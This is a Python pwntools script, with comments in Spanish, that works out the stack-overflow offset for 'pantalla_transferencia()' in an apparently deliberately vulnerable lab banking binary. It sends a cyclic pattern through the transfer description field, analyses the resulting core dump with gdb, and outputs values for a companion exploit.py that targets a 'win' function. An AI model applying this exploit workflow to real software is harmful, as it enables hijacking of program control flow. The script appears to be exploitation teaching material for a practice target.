#!/usr/bin/env python3
# ============================================================
#  find_offset.py
#  Calcula, en ESTA maquina, cuantos bytes hay que rellenar
#  antes de sobrescribir la direccion de retorno de
#  pantalla_transferencia() (cajero.c).
#
#  El offset puede variar entre maquinas segun la version de
#  gcc/glibc, asi que conviene recalcularlo en cada entorno en
#  vez de asumir un valor fijo copiado de otra maquina.
#
#  Requisitos:
#    - gdb instalado (sudo apt install gdb)
#    - pwntools instalado (pip install pwntools --break-system-packages)
#    - ulimit -c unlimited
#    - core_pattern simple, p.ej.:  echo core | sudo tee /proc/sys/kernel/core_pattern
#    - ./buck_bank compilado con 'make vuln' en este mismo directorio
#
#  Uso:
#    ulimit -c unlimited
#    python3 find_offset.py
# ============================================================

from pwn import *
import glob, os, subprocess, time, re

context.arch = 'amd64'
context.log_level = 'error'

BIN = "./buck_bank"


def crear_cuenta(p, numero, titular, tipo, saldo):
    p.recvuntil(b"Seleccione una opcion: "); p.sendline(b"2")
    p.recvuntil(b"Seleccione una opcion: "); p.sendline(b"1")
    p.recvuntil(b"Numero de cuenta : ");     p.sendline(numero)
    p.recvuntil(b"Titular          : ");     p.sendline(titular)
    p.recvuntil(b"Tipo (1=Corriente, 2=Ahorro): "); p.sendline(str(tipo).encode())
    p.recvuntil(b"Saldo inicial    : ");      p.sendline(str(saldo).encode())
    p.recvuntil(b"ENTER para continuar...");  p.sendline(b"")
    p.recvuntil(b"Seleccione una opcion: ");  p.sendline(b"0")


def main():
    # Borramos cores viejos para no confundirnos de fichero.
    for f in glob.glob("core*"):
        try:
            os.remove(f)
        except OSError:
            pass

    payload = cyclic(400)

    p = process(BIN, stdin=process.PTY, stdout=process.PTY)
    pid = p.pid

    p.recvuntil(b"ENTER para continuar..."); p.sendline(b"")
    crear_cuenta(p, b"1111", b"Alice", 1, 100)
    crear_cuenta(p, b"2222", b"Bob",   1, 100)

    p.recvuntil(b"Seleccione una opcion: "); p.sendline(b"4")
    p.recvuntil(b"Seleccione una opcion: "); p.sendline(b"3")
    p.recvuntil(b"Cuenta origen : ");  p.sendline(b"1111")
    p.recvuntil(b"Cuenta destino: ");  p.sendline(b"2222")
    p.recvuntil(b"Importe (EUR): ");   p.sendline(b"10")
    p.recvuntil(b"Concepto      : ");  p.sendline(payload)

    # gd_transferir fallara (origen/destino ya corruptos) y el programa
    # se quedara esperando un ENTER justo ANTES del "return" que usa la
    # direccion de retorno sobrescrita. Se lo damos para que la ejecute.
    p.recvuntil(b"ENTER para continuar...")
    p.sendline(b"")

    log.info("Esperando a que el proceso 'crashee' con el patron ciclico...")
    p.wait(timeout=5)

    time.sleep(0.3)  # dar tiempo al kernel a volcar el core a disco

    candidatos = sorted(
        glob.glob(f"core.{pid}") + glob.glob("core") + glob.glob(f"core-{pid}*"),
        key=os.path.getmtime, reverse=True
    )
    if not candidatos:
        log.error(
            "No se encontro ningun core. Revisa:\n"
            "  ulimit -c unlimited\n"
            "  cat /proc/sys/kernel/core_pattern   (debe ser algo simple como 'core')\n"
            "Si tu sistema usa apport/systemd-coredump, prueba:\n"
            "  echo core | sudo tee /proc/sys/kernel/core_pattern"
        )
        return

    corefile = candidatos[0]
    log.info(f"Analizando {corefile} con gdb...")

    gdb_out = subprocess.run(
        ["gdb", "-batch", "-ex", "bt", BIN, corefile],
        capture_output=True, text=True
    ).stdout
    print(gdb_out)

    # Buscamos la primera frame con direccion "rara" (patron ciclico, no
    # resuelta a ningun simbolo: "#N  0x6261616... in ?? ()").
    m = re.search(r"#\d+\s+(0x[0-9a-f]{16})\s+in\s+\?\?", gdb_out)
    if not m:
        log.error(
            "No se encontro una direccion de retorno corrupta en el 'bt'.\n"
            "Puede que el offset de 400 bytes no sea suficiente, o que el "
            "crash no haya llegado a producirse. Revisa el 'bt' de arriba a mano."
        )
        return

    saved_rip = int(m.group(1), 16)
    offset = cyclic_find(saved_rip)

    print(f"\n[+] Valor corrupto encontrado en la pila : {hex(saved_rip)}")
    print(f"[+] OFFSET calculado hasta la direccion de retorno : {offset}")
    print("\nActualiza exploit.py con:")
    print(f"    OFFSET   = {offset}")
    print("    WIN_ADDR = <direccion de 'nm buck_bank | grep win'>")


if __name__ == "__main__":
    main()